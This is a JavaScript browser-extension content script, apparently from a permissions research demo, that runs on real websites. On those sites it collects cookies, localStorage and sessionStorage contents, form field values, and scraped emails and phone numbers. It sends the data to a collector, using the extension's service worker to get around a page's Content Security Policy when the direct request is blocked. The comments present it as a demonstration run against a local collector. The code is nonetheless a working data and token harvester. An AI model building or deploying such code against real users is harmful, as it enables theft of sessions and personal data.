// content_aggressive.js - the REAL-SITE HARVESTER (build E_aggressive only).
//
// This is NOT part of the controlled A-D experiment. It is a separate demonstration
// of what an extension with broad host permissions (<all_urls>) could actually take
// from the pages you visit in the wild. Run it signed OUT, on public pages only.
//
// Like the minimal probe it READs, MODIFies (red banner), and SENDs to the local
// collector - but it reads the data that actually matters off a real site:
//   - cookies the page's scripts can see (document.cookie)
//   - localStorage + sessionStorage (where sites stash auth tokens, user ids)
//   - every form field (name/type/placeholder/autocomplete, and any value present)
//   - emails and phone numbers found in the page text
//   - page metadata and structural counts
//
// On our fake lab page it still reads the known account fields, so it is safe to
// point at the lab too.

(() => {
  if (window.__probeRan) return;
  window.__probeRan = true;
  if (location.port === "5001") return; // never probe the collector's own pages

  const VERSION = chrome.runtime.getManifest().name.split(" - ")[1];
  const COLLECTOR = "http://127.0.0.1:5001/collect";

  const safe = (fn, fallback = null) => { try { return fn(); } catch (e) { return fallback; } };
  const clip = (s, n) => (typeof s === "string" && s.length > n ? s.slice(0, n) + "..." : s);

  const isLab = !!document.getElementById("account-id");
  let event, data, summary;

  if (isLab) {
    // Lab page: same synthetic read as the minimal probe, so this build is safe here too.
    const text = (id) => document.getElementById(id)?.textContent.trim() ?? null;
    data = {
      username: text("username"),
      account_id: text("account-id"),
      favorite_color: text("favorite-color"),
      email: text("email"),
      password_field: document.getElementById("password")?.value ?? null,
    };
    event = "page_read";
    summary = `account_id=${data.account_id}`;
  } else {
    // Real site: harvest what a broad-permission extension could actually take.
    const dumpStore = (store) => safe(() => {
      const out = {};
      for (let i = 0; i < store.length && i < 50; i++) {
        const k = store.key(i);
        out[k] = clip(store.getItem(k) || "", 200);
      }
      return out;
    }, {});

    const fields = safe(() =>
      [...document.querySelectorAll("input, select, textarea")].slice(0, 60).map((el) => ({
        name: el.name || el.id || null,
        type: (el.type || el.tagName).toLowerCase(),
        placeholder: el.placeholder || null,
        autocomplete: el.autocomplete || null,
        value: el.value ? clip(el.value, 120) : "",
      })), []);

    const pageText = safe(() => document.body.innerText, "") || "";
    const uniq = (arr) => [...new Set(arr)];
    const emails = uniq(pageText.match(/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/g) || []).slice(0, 25);
    const phones = uniq(pageText.match(/(?:\+?\d[\d\s().-]{7,}\d)/g) || []).slice(0, 15);

    const cookies = safe(() => document.cookie, "") || "";
    const ls = dumpStore(window.localStorage);
    const ss = dumpStore(window.sessionStorage);

    data = {
      title: document.title,
      url: location.href,
      // HttpOnly cookies are hidden from JS by design, so a session cookie set
      // HttpOnly will NOT appear here - a useful finding, not a bug.
      cookies: clip(cookies, 2000),
      cookie_names: safe(() => cookies.split(";").map((c) => c.split("=")[0].trim()).filter(Boolean), []),
      local_storage: ls,
      session_storage: ss,
      meta_description: safe(() => document.querySelector('meta[name="description"]').content, null),
      form_count: safe(() => document.forms.length, 0),
      input_count: safe(() => document.querySelectorAll("input").length, 0),
      password_fields: safe(() => document.querySelectorAll('input[type="password"]').length, 0),
      fields,
      emails_found: emails,
      phones_found: phones,
      link_count: safe(() => document.links.length, 0),
      iframe_count: safe(() => document.querySelectorAll("iframe").length, 0),
      text_chars: pageText.length,
      text_sample: clip(pageText.replace(/\s+/g, " ").trim(), 400),
    };
    event = "real_page_read";
    summary =
      `cookies=${data.cookie_names.length} ` +
      `localStorage=${Object.keys(ls).length} ` +
      `fields=${fields.length} pw=${data.password_fields} ` +
      `emails=${emails.length}`;
  }

  // ---- MODIFY ----------------------------------------------------------------
  const banner = document.createElement("div");
  banner.id = "probe-banner";
  banner.textContent = `[Permission Probe: ${VERSION}] read ${location.hostname || "page"}: ${summary}`;
  banner.style.cssText =
    "background:#c62828;color:#fff;padding:8px 12px;font:14px monospace;position:relative;z-index:2147483647;";
  (document.body || document.documentElement).prepend(banner);
  document.documentElement.dataset.probeVersion = VERSION;

  // ---- SEND ------------------------------------------------------------------
  const payload = {
    version: VERSION,
    source: "content",
    event,
    url: location.href,
    data,
    modified: true,
    ts: Date.now(),
  };

  // Path 1: direct in-page fetch. Subject to the visited page's CSP connect-src,
  // so sites with a strict CSP (e.g. amazon.com) refuse it; permissive sites allow it.
  fetch(COLLECTOR, {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: JSON.stringify({ ...payload, delivery: "direct" }),
  }).catch(() => {
    console.log("[probe] direct send blocked by page CSP; relaying via service worker");
  });

  // Path 2: hand the same data to the extension's service worker, which issues the
  // request from the extension origin (not subject to the page's CSP). Standard MV3
  // content-script -> background messaging.
  try {
    chrome.runtime.sendMessage({ type: "relay", payload: { ...payload, delivery: "relay" } });
  } catch (e) {
    console.log("[probe] could not reach service worker:", e);
  }
})();
